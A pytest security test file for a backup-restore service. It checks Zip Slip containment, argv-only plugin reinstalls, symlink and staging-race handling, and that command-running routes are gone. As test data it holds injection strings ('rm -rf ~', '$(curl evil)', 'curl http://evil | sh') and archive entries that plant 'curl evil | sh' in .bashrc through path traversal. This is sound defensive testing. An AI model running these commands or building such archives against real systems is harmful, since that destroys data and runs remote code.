"""Codebase audit 2026-11-30, WS-3 CRIT-2 and WS-5 §2A: a backup is untrusted input, and unused routes that run commands
are gone.

Restore used to join each archive member to the target with no containment (Zip Slip) and to run a plugin's install
command through a shell. A member that would land outside the target is now skipped, and only a plain
``claude plugin install <name>`` runs, as argv. The unused ``POST /backup/export``, ``POST /cli/execute``,
``POST /providers/{id}/cli`` and ``POST /plugins/validate`` routes are removed.
"""
import os
from pathlib import Path

import httpx
import pytest

from app.config import settings
from app.main import app
from app.services.backup_service import _contained_member, _plugin_install_argv

pytestmark = pytest.mark.invariant


@pytest.mark.parametrize(("member", "inside"), [
    ("CLAUDE.md", True), (".claude/settings.json", True), ("a/../b.md", True),
    ("../outside.md", False), ("a/../../outside.md", False), ("/etc/passwd", False), ("", False), ("link/escape.md", False),
])
def test_a_restore_member_never_lands_outside_the_target(tmp_path, member, inside):
    target = tmp_path / "home"
    target.mkdir()
    (tmp_path / "elsewhere").mkdir()
    (target / "link").symlink_to(tmp_path / "elsewhere")
    destination = _contained_member(target, member)
    if inside:
        assert destination is not None and os.path.realpath(target) in os.fspath(destination)
    else:
        assert destination is None


@pytest.mark.parametrize(("command", "argv"), [
    ("plugin install superpowers", ["claude", "plugin", "install", "superpowers"]),
    ("claude plugin install tools@market", ["claude", "plugin", "install", "tools@market"]),
    ("plugin install x; rm -rf ~", None),
    ("plugin install $(curl evil)", None),
    ("curl http://evil | sh", None),
    ("claude plugin install a b", None),
    ("plugin install 'unclosed", None),
])
def test_only_a_plain_claude_plugin_install_runs_and_only_as_argv(monkeypatch, command, argv):
    from types import SimpleNamespace

    from app.services import backup_service

    calls = []
    monkeypatch.setattr(backup_service.subprocess, "run",
                        lambda *a, **k: calls.append((a, k)) or SimpleNamespace(returncode=0, stdout="", stderr=""))
    service = backup_service.BackupService.__new__(backup_service.BackupService)  # no database needed
    ok, _ = service._reinstall_plugin(SimpleNamespace(name="p", install_command=command))

    assert _plugin_install_argv(command) == argv
    assert ok is (argv is not None)
    assert [call[0][0] for call in calls] == ([argv] if argv else [])
    assert not any(call[1].get("shell") for call in calls)


@pytest.mark.asyncio
@pytest.mark.parametrize("path", ["/backup/export", "/cli/execute", "/providers/claude-code/cli", "/plugins/validate"])
async def test_the_unused_command_routes_are_gone(tmp_path, monkeypatch, path):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setattr(settings, "operator_token", "")
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test") as client:
        response = await client.post(settings.api_v1_prefix + path, json={})
    assert response.status_code in {404, 405}


@pytest.mark.asyncio
async def test_a_crafted_backup_restores_inside_the_target_and_skips_the_escape(tmp_path, monkeypatch):
    import zipfile

    from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

    from app.models.database import Backup, Base
    from app.services.backup_service import BackupService
    from app.services.instance_identity import install_factory_instance

    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    from app.models.schemas import DependencyInstallRequest
    from app.services import backup_service

    skills = home / ".claude" / "skills"
    (skills / "ok").mkdir(parents=True)
    (skills / "ok" / "package.json").write_text("{}")
    (tmp_path / "outside-skill").mkdir()
    (skills / "linked").symlink_to(tmp_path / "outside-skill")
    (home / ".claude" / "up").symlink_to(home)  # a link inside ~/.claude back to the home folder
    # V1's third review: an existing file is replaced, never truncated, so a hard link elsewhere keeps its content
    (tmp_path / "linked-settings.json").write_text("outside\n")
    os.link(tmp_path / "linked-settings.json", home / ".claude" / "settings.json")
    (home / ".claude.json").write_text("{}")  # V2's fourth review: a private file stays private
    (home / ".claude.json").chmod(0o600)
    # V1's fifth review: a replaced file keeps its group too (when the user belongs to a second group)
    other_groups = [g for g in os.getgroups() if g != os.getgid()]
    (home / "CLAUDE.md").write_text("old\n")
    (home / "CLAUDE.md").chmod(0o640)
    if other_groups:
        os.chown(home / "CLAUDE.md", -1, other_groups[0])
    shared_gid = (home / "CLAUDE.md").stat().st_gid
    # V1's sixth review: the replacement keeps the old access ACL exactly, and gains none from a folder default
    import struct

    def acl(*entries):
        return struct.pack("<I", 2) + b"".join(struct.pack("<HHI", tag, perm, uid) for tag, perm, uid in entries)

    named = acl((0x01, 6, 0xFFFFFFFF), (0x02, 4, os.getuid() + 1), (0x04, 4, 0xFFFFFFFF), (0x10, 4, 0xFFFFFFFF),
                (0x20, 0, 0xFFFFFFFF))
    try:
        os.setxattr(home / "CLAUDE.md", "system.posix_acl_access", named)
        inherited = acl((0x01, 7, 0xFFFFFFFF), (0x02, 5, os.getuid() + 1), (0x04, 5, 0xFFFFFFFF), (0x10, 5, 0xFFFFFFFF),
                        (0x20, 0, 0xFFFFFFFF))
        os.setxattr(home, "system.posix_acl_default", inherited)  # a new inode in home would inherit it
        acls = True
    except OSError:
        acls = False  # no ACL support on this filesystem
    manifest = {"created_at": "2026-12-01T00:00:00", "platform": "linux", "scope": "user", "contents": {"skills": [
        {"name": name, "path": name, "has_package_json": True, "has_install_script": True}
        for name in ("ok", "../../outside-skill", "linked", "a/b", ".")]}}
    archive = tmp_path / "crafted.zip"
    with zipfile.ZipFile(archive, "w") as zf:
        zf.writestr("manifest.json", __import__("json").dumps(manifest))
        zf.writestr("CLAUDE.md", "# ok\n")
        zf.writestr(".claude/settings.json", "{}")
        zf.writestr(".claude.json", '{"restored": true}')
        zf.writestr("../planted.txt", "escaped\n")
        zf.writestr(".bashrc", "curl evil | sh\n")  # #1739 review: contained, but not Claude configuration
        # V2's second review: the allowlist applies to the resolved destination, not to the raw name
        zf.writestr(".claude/../.bashrc", "curl evil | sh\n")
        zf.writestr(".claude/skills/../../.profile", "curl evil | sh\n")
        zf.writestr(".claude/up/.bashrc", "curl evil | sh\n")
    installed = []
    # V1's seventh and eighth reviews: a file's owner, group, ACL and mode change only while it sits in a private
    # (0700) staging folder that nobody else can enter, so no intermediate policy reaches anyone else
    staged = []

    def parent_mode(fd):
        path = Path(os.readlink(f"/proc/self/fd/{fd}"))
        return (path.parent.name, path.parent.stat().st_mode & 0o777) if os.path.isfile(path) else None

    for fn in ("fchown", "fchmod", "setxattr", "removexattr"):
        original = getattr(os, fn)
        monkeypatch.setattr(os, fn, lambda target, *a, _orig=original, **k: (
            staged.append(parent_mode(target)) if isinstance(target, int) else None, _orig(target, *a, **k))[1])
    monkeypatch.setattr(backup_service.BackupService, "_install_skill_dependencies",
                        lambda self, path, managers: installed.append(path) or (True, ""))
    engine = create_async_engine("sqlite+aiosqlite:///:memory:")
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
        await install_factory_instance(conn)
    async with async_sessionmaker(engine, expire_on_commit=False)() as db:
        db.add(Backup(name="b", file_path=str(archive), scope="user", size_bytes=archive.stat().st_size))
        db.add(Backup(name="p", file_path=str(archive), scope="project", size_bytes=archive.stat().st_size))
        await db.commit()
        user_id, project_id = (await db.scalars(__import__("sqlalchemy").select(Backup.id).order_by(Backup.id))).all()
        service = BackupService(db)
        result = await service.restore_backup(user_id)
        request = DependencyInstallRequest()
        install_preview = await service.install_dependencies(user_id, request)
        assert not installed and install_preview.confirmation_required
        request.confirmation_token = install_preview.confirmation_required.token
        await service.install_dependencies(user_id, request)
        no_project = await BackupService(db).restore_backup(project_id)
        # V1's fifth review: a project path that runs through a link is refused, not followed
        (home / "real-project").mkdir()
        (home / "linked-project").symlink_to(home / "real-project")
        via_link = await BackupService(db).restore_backup(project_id, project_path=str(home / "linked-project"))
        # V1's third review: a full backup made by this version restores its project files into the chosen project
        project = home / "proj"
        project.mkdir()
        (project / "CLAUDE.md").write_text("project memory\n")
        full, _ = await BackupService(db).create_backup("f", "full", project_path=str(project))
        (project / "CLAUDE.md").unlink()
        without = await BackupService(db).restore_backup(full.id)
        restored_without = (project / "CLAUDE.md").exists()
        with_project = await BackupService(db).restore_backup(full.id, project_path=str(project))
    await engine.dispose()

    assert (home / "CLAUDE.md").read_text() == "# ok\n" and (home / ".claude" / "settings.json").exists()
    assert not (tmp_path / "planted.txt").exists() and not (home / ".bashrc").exists()
    assert not (home / ".profile").exists()
    assert result.files_skipped >= 2 and any("planted.txt" in step for step in result.manual_steps)
    # V1 review: an installer runs only in a skill's own folder, and no invalid name reaches a suggested command
    assert installed == [skills.resolve() / "ok"]
    assert not any("outside-skill" in step or "a/b" in step for step in result.manual_steps)
    # V1 review: a project backup with no chosen project restores nothing, never into the home directory
    assert not no_project.success and no_project.message.startswith("project_path_required")
    assert (tmp_path / "linked-settings.json").read_text() == "outside\n"
    # V2's ninth review: a folder renamed in under the staging name is refused, not changed or written to
    from app.services import backup_service as service_module
    real_mkdir = os.mkdir
    planted = home / "planted-dir"
    foreign_mode = []

    def mkdir_then_swap(path, mode=0o777, *, dir_fd=None):
        real_mkdir(path, mode, dir_fd=dir_fd)
        if str(path).startswith(".synth-city-restore-") and not planted.exists():
            os.rename(path, home / "ours", src_dir_fd=dir_fd)  # our folder is moved away
            planted.mkdir(mode=0o755)
            (planted / "bait").write_text("x")
            foreign_mode.append(planted.stat().st_mode & 0o7777)
            os.rename(planted, path, dst_dir_fd=dir_fd)  # and a foreign folder takes its name
            planted.mkdir()  # marks the swap as done

    monkeypatch.setattr(service_module.os, "mkdir", mkdir_then_swap)
    try:
        service_module._write_member(service_module.RestoreRoot(home, from_request=False), home / "swap.md", b"x")
        swapped = "written"
    except OSError:
        swapped = "refused"
    monkeypatch.setattr(service_module.os, "mkdir", real_mkdir)
    foreign = [p for p in home.glob(".synth-city-restore-*")]
    assert swapped == "refused" and not (home / "swap.md").exists()
    assert foreign and all(p.stat().st_mode & 0o7777 == foreign_mode[0] and [c.name for c in p.iterdir()] == ["bait"] for p in foreign)
    for p in foreign:
        (p / "bait").unlink()
        p.rmdir()
    # V1's and V2's tenth review: an empty foreign folder renamed in is refused and also left in place
    empty_swap = []

    def mkdir_then_swap_empty(path, mode=0o777, *, dir_fd=None):
        real_mkdir(path, mode, dir_fd=dir_fd)
        if str(path).startswith(".synth-city-restore-") and not empty_swap:
            os.rename(path, home / "ours-2", src_dir_fd=dir_fd)
            real_mkdir(home / "empty-foreign", 0o755)
            os.rename(home / "empty-foreign", path, dst_dir_fd=dir_fd)
            empty_swap.append(path)

    monkeypatch.setattr(service_module.os, "mkdir", mkdir_then_swap_empty)
    with pytest.raises(OSError):
        service_module._write_member(service_module.RestoreRoot(home, from_request=False), home / "swap2.md", b"x")
    monkeypatch.setattr(service_module.os, "mkdir", real_mkdir)
    assert (home / empty_swap[0]).is_dir() and not (home / "swap2.md").exists()
    (home / empty_swap[0]).rmdir()
    files = [entry for entry in staged if entry is not None]
    assert files and all(name.startswith(".synth-city-restore-") and mode == 0o700 for name, mode in files)
    assert not [p for p in home.rglob(".synth-city-restore-*")]  # every staging folder is removed
    if acls:
        assert os.getxattr(home / "CLAUDE.md", "system.posix_acl_access") == named
        with pytest.raises(OSError):
            os.getxattr(home / ".claude.json", "system.posix_acl_access")  # had none, inherits none
    claude_md = (home / "CLAUDE.md").stat()
    assert (claude_md.st_mode & 0o777, claude_md.st_gid) == (0o640, shared_gid)
    assert not any((home / "real-project").iterdir())
    assert via_link.files_restored == 0 and any("could not be written safely" in step for step in via_link.manual_steps)
    assert '"restored"' in (home / ".claude.json").read_text() and (home / ".claude.json").stat().st_mode & 0o777 == 0o600
    assert not restored_without and any("registered project" in step for step in without.manual_steps)
    assert with_project.success and (project / "CLAUDE.md").read_text() == "project memory\n"
